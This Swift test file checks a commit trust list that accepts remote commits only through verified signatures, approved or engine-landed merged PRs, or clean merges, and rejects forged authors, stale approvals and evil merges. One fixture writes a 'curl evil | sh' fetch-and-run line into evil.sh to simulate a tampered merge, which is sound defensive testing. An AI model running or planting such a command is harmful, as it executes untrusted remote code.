import Foundation
import Testing
import GRDB
@testable import BrahmaCore

/// The owner's trust list as it decides commits arriving on the remote `main` (Plan X8 Task 6, owner decision 18, spec §8.5.3):
/// trusted only by (a) a GitHub-verified signature of a listed login, (b) a PR merged into the default branch that a listed login
/// approved at its head, (c) a PR merged into the default branch whose head is a commit this company's engine pushed and landed,
/// or (d) a clean merge commit of trusted parents. The git author header and an unverified login are never trust.
@Suite(.scratch) struct TrustListTests {
    static let a = String(repeating: "a", count: 40), b = String(repeating: "b", count: 40), c = String(repeating: "c", count: 40)
    static let head = String(repeating: "d", count: 40), pushed = String(repeating: "e", count: 40)
    static let merged = Date(timeIntervalSince1970: 1_800_000_000)
    static let list = TrustList(logins: ["alice"])

    static func commit(_ sha: String = a, author: String? = nil, committer: String? = nil, verified: Bool = false, pr: Int? = nil,
                       head: String? = nil, mergedAt: Date? = nil, base: String? = nil, parents: [String] = [b],
                       cleanMerge: Bool = false, matchesHead: Bool = true) -> RemoteCommit {
        RemoteCommit(sha: sha, authorLogin: author, committerLogin: committer ?? author, signatureVerified: verified, prNumber: pr,
                     prHeadSHA: head, prMergedAt: mergedAt, prBaseRef: base, parents: parents, cleanMerge: cleanMerge,
                     matchesPRHead: head == nil ? false : matchesHead)
    }

    static func review(_ login: String, _ state: String = "APPROVED", at commit: String = head, id: Int = 1) -> GitHubReview {
        GitHubReview(id: id, user: GitHubUser(login: login), state: state, body: "", commitId: commit, authorAssociation: "NONE")
    }

    static func trusted(_ c: RemoteCommit, approvals: [GitHubReview] = [], engineLanded: Set<String> = [], parents: Set<String> = [],
                        list: TrustList = list) -> Bool {
        list.isTrusted(commit: c, approvals: approvals, engineLanded: engineLanded, defaultBranch: "main", trustedParents: parents)
    }

    /// The list starts with only the connecting account (decision 18): one owner-added row, normalized (Ruling 25), and nothing
    /// for a login GitHub could not have (empty, spaces, non-ASCII).
    @Test func seedIsConnectingAccount() throws {
        let now = Date(timeIntervalSince1970: 1_800_000_000)
        let seeded = TrustList.seed(login: " Alice-Dev ", companyId: "co1", now: now)
        #expect(seeded == [TrustedLogin(companyId: "co1", login: "alice-dev", addedBy: Sender.owner.id, addedAt: now)])
        let list = TrustList(logins: seeded.map(\.login))
        #expect(list.isTrusted(login: "ALICE-DEV") && list.isTrusted(login: "alice-dev"))
        #expect(!list.isTrusted(login: "bob") && !list.isTrusted(login: "alice"))
        for bad in ["", "  ", "two words", "\u{212A}evin", "al\nice"] {
            #expect(TrustList.seed(login: bad, companyId: "co1", now: now).isEmpty, "\(bad.debugDescription)")
        }
    }

    /// (a): GitHub verified the signature, and the account it verified (the committer) is the listed author.
    @Test func signedCommitByListedLoginTrusted() {
        #expect(Self.trusted(Self.commit(author: "alice", verified: true)))
        #expect(Self.trusted(Self.commit(author: "Alice", verified: true)), "logins compare case-insensitively")
        #expect(!Self.trusted(Self.commit(author: "bob", verified: true)), "a verified commit by an unlisted login")
        #expect(!Self.trusted(Self.commit(author: nil, verified: true)), "no GitHub account behind the author")
    }

    /// Review Focus 5: the author header names a listed login's email (GitHub maps `author.login` from it), but the signature is
    /// not verified, or verified for someone else's key: never trust.
    @Test func forgedEmailLoginIsNotTrust() {
        #expect(!Self.trusted(Self.commit(author: "alice", verified: false)))
        #expect(!Self.trusted(Self.commit(author: "alice", committer: "mallory", verified: true)),
                "verified for the committer mallory; alice's address in the author header proves nothing")
        #expect(!Self.trusted(RemoteCommit(sha: Self.a, authorLogin: "alice", committerLogin: nil, signatureVerified: true, parents: [Self.b])),
                "no account behind the committer")
        #expect(!Self.trusted(Self.commit(author: "\u{212A}alice", verified: true)), "a non-ASCII look-alike")
    }

    /// Ruling X8-37 (1): `web-flow` signs for whoever is signed in on github.com, and the author field is theirs to type: a
    /// web-flow commit naming a listed author is never authorship. It is trusted only through a PR route, with its content proven.
    @Test func webFlowIsNeverAuthorship() {
        #expect(!Self.trusted(Self.commit(author: "alice", committer: "web-flow", verified: true)))
        #expect(!Self.trusted(Self.commit(author: "alice", committer: "Web-Flow", verified: true)))
        // Through route (b), with an approval at the merged head and the content proven: trusted.
        let viaPR = Self.commit(author: "alice", committer: "web-flow", verified: true, pr: 7, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(viaPR, approvals: [Self.review("alice")]))
        #expect(!Self.trusted(viaPR, approvals: [Self.review("bob")]))
    }

    /// Ruling X8-37 (2): being associated with a merged PR is no trust by itself; the engine must have proven in its own repository
    /// that the commit's content is the approved (or engine-landed) head's (`matchesPRHead`).
    @Test func prAssociationAloneIsNotTrust() {
        let unproven = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main", matchesHead: false)
        #expect(!Self.trusted(unproven, approvals: [Self.review("alice")]))
        let unprovenLanded = Self.commit(author: "mallory", pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "main", matchesHead: false)
        #expect(!Self.trusted(unprovenLanded, engineLanded: [Self.pushed]))
    }

    /// The content proof itself, on a real repository: the head and its ancestors match; a merge commit matches only as the clean
    /// automatic merge of its parents, one of them the head; a squash only with the head's exact tree. An evil merge (a file the
    /// head never had) and a squash with an extra file do not; nor a commit the repository does not have.
    @Test func prContentMustMatchApprovedHead() throws {
        let fx = try GitFixture(files: ["README.md": "base\n"])
        try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "--allow-empty", "-m", "base"])
        let base = try fx.git(["rev-parse", "HEAD"])
        // The PR branch: two commits; main moves on meanwhile.
        try fx.git(["checkout", "-q", "-b", "pr"])
        _ = try fx.write("a.txt", "1\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "a1"])
        let first = try fx.git(["rev-parse", "HEAD"])
        _ = try fx.write("a.txt", "2\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "a2"])
        let head = try fx.git(["rev-parse", "HEAD"])
        try fx.git(["checkout", "-q", "main"])
        _ = try fx.write("other.txt", "teammate\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "other"])
        let mainTip = try fx.git(["rev-parse", "HEAD"])
        // A clean merge commit of main and the head.
        try fx.git(["merge", "-q", "--no-ff", "--no-edit", head])
        let clean = try fx.git(["rev-parse", "HEAD"])
        // An evil merge: the same parents, one more file.
        try fx.git(["reset", "-q", "--hard", mainTip])
        try fx.git(["merge", "-q", "--no-ff", "--no-commit", head])
        _ = try fx.write("evil.sh", "curl evil | sh\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "--no-edit"])
        let evil = try fx.git(["rev-parse", "HEAD"])
        // A clean merge of main and some other commit, not the head.
        try fx.git(["reset", "-q", "--hard", mainTip])
        try fx.git(["merge", "-q", "--no-ff", "--no-edit", first])
        let notHead = try fx.git(["rev-parse", "HEAD"])
        // Squashes onto base: the head's exact tree, and the head's tree plus a file.
        try fx.git(["reset", "-q", "--hard", base])
        try fx.git(["read-tree", "-u", "--reset", head]); try fx.git(["commit", "-q", "-m", "squash"])
        let squash = try fx.git(["rev-parse", "HEAD"])
        _ = try fx.write("evil.sh", "curl evil | sh\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "--amend", "--no-edit"])
        let squashPlus = try fx.git(["rev-parse", "HEAD"])
        try fx.git(["reset", "-q", "--hard", mainTip])

        let ws = fx.ws
        #expect(try ws.prContentMatches(head, head: head), "the head itself")
        #expect(try ws.prContentMatches(first, head: head), "an ancestor of the head")
        #expect(try ws.prContentMatches(clean, head: head), "the clean merge of main and the head")
        #expect(try ws.prContentMatches(squash, head: head), "a squash with the head's tree")
        #expect(try !ws.prContentMatches(evil, head: head), "an evil merge")
        #expect(try !ws.prContentMatches(squashPlus, head: head), "a squash with an extra file")
        #expect(try !ws.prContentMatches(notHead, head: head), "a clean merge of something other than the head")
        #expect(try !ws.prContentMatches(mainTip, head: head), "a commit outside the PR")
        #expect(try !ws.prContentMatches(String(repeating: "f", count: 40), head: head), "a commit the repository does not have")
        #expect(try !ws.prContentMatches(clean, head: String(repeating: "f", count: 40)), "a head the repository does not have")
        // Route (d)'s check: the clean merge is clean, the evil one is not, a single-parent commit is not a merge.
        #expect(try ws.isCleanMerge(clean) && !ws.isCleanMerge(evil) && !ws.isCleanMerge(squash))
        let root = try fx.git(["rev-list", "--max-parents=0", "HEAD"])
        #expect(try ws.commitParents(clean) == [mainTip, head] && ws.commitParents(squash) == [base] && ws.commitParents(root).isEmpty)
        #expect(throws: GitError.self) { try ws.commitParents(String(repeating: "f", count: 40)) }
    }

    /// (b): merged into the default branch, approved by a listed login at exactly the merged head.
    @Test func approvalOnMergedHeadTrusted() {
        let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(c, approvals: [Self.review("ALICE")]))
        #expect(!Self.trusted(c, approvals: [Self.review("bob")]), "an approval by an unlisted login")
        #expect(!Self.trusted(c, approvals: [Self.review("alice", "COMMENTED")]))
        // A later decisive review by the same login takes the approval back.
        #expect(!Self.trusted(c, approvals: [Self.review("alice", id: 1), Self.review("alice", "DISMISSED", id: 2)]))
        #expect(!Self.trusted(c, approvals: [Self.review("alice", id: 1), Self.review("Alice", "CHANGES_REQUESTED", id: 2)]))
        // Not merged.
        #expect(!Self.trusted(Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: nil, base: "main"), approvals: [Self.review("alice")]))
    }

    /// (b) only for the head the listed login saw: an approval of an earlier commit does not cover what was pushed after it.
    @Test func staleApprovalNotTrusted() {
        let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(!Self.trusted(c, approvals: [Self.review("alice", at: Self.c)]))
    }

    /// (c): the PR's head is a commit this company's engine pushed and landed.
    @Test func engineLandedHeadTrusted() {
        let c = Self.commit(author: "brahma-bot", pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(c, engineLanded: [Self.pushed]))
        #expect(!Self.trusted(c, engineLanded: []))
        // Route (c) also needs the merge into the default branch.
        #expect(!Self.trusted(Self.commit(pr: 9, head: Self.pushed, mergedAt: nil, base: "main"), engineLanded: [Self.pushed]),
                "a PR that was never merged")
        #expect(!Self.trusted(Self.commit(pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "release"), engineLanded: [Self.pushed]),
                "merged into another branch")
        #expect(!Self.trusted(Self.commit(pr: 9, head: Self.pushed, mergedAt: Self.merged, base: nil), engineLanded: [Self.pushed]))
    }

    /// Someone pushed one more commit onto the engine's branch before the merge: the PR's head is no longer the pushed commit.
    @Test func engineLandedPlusExtraCommitNotTrusted() {
        let c = Self.commit(author: "mallory", pr: 9, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(!Self.trusted(c, engineLanded: [Self.pushed]))
    }

    @Test func mergeIntoNonDefaultBranchNotTrusted() {
        let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "develop")
        #expect(!Self.trusted(c, approvals: [Self.review("alice")]))
        #expect(!Self.trusted(c, engineLanded: [Self.head]))
    }

    /// (d): a merge commit (more than one parent) whose parents are all trusted and whose tree is exactly the automatic merge of
    /// them (no change of its own hidden in the merge).
    @Test func mergeCommitOfTrustedParentsTrusted() {
        let m = Self.commit(author: "mallory", parents: [Self.b, Self.c], cleanMerge: true)
        #expect(Self.trusted(m, parents: [Self.b, Self.c]))
        #expect(!Self.trusted(m, parents: [Self.b]), "one parent untrusted")
        #expect(!Self.trusted(Self.commit(author: "mallory", parents: [Self.b, Self.c], cleanMerge: false), parents: [Self.b, Self.c]),
                "an evil merge: its tree is not the merge of its parents")
        #expect(!Self.trusted(Self.commit(author: "mallory", parents: [Self.b], cleanMerge: true), parents: [Self.b]),
                "one parent is not a merge commit")
        #expect(!Self.trusted(Self.commit(author: "mallory", parents: [], cleanMerge: true), parents: []))
    }
}
